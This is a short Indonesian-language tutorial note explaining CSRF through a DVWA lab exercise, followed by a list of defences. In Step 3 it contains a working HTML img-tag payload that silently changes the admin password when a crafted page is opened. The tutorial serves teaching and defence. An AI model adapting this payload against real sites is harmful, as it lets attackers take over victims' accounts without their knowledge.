# 🔄 CSRF (Cross-Site Request Forgery)

## Apa itu?
Menipu browser korban untuk melakukan aksi yang gak diinginkan (ganti password, transfer duit) tanpa korban sadar.

## Analogi
Kamu menipu resepsionis hotel: *"Tolong ganti password kamar 401"* — resepsionis nurut tanpa tanya!

## Praktek di DVWA

### Step 1: Login → Buka CSRF menu
### Step 2: Lihat URL Ganti Password
```
http://localhost:8080/vulnerabilities/csrf/?password_new=BARU&password_conf=BARU&Change=Change
```

### Step 3: Buat Halaman Palsu
```html
<img src="http://localhost:8080/vulnerabilities/csrf/?password_new=hacked&password_conf=hacked&Change=Change">
```
- Buka halaman ini → Password admin langsung berubah!

### Step 4: Reset Password
Jangan lupa reset password admin setelah demo!

## Pertahanan
- ✅ **CSRF Token** — token unik di setiap form
- ✅ **SameSite Cookie** — cookie gak dikirim cross-site
- ✅ **Re-authentication** untuk aksi sensitif
- ✅ **Referer/Origin check**
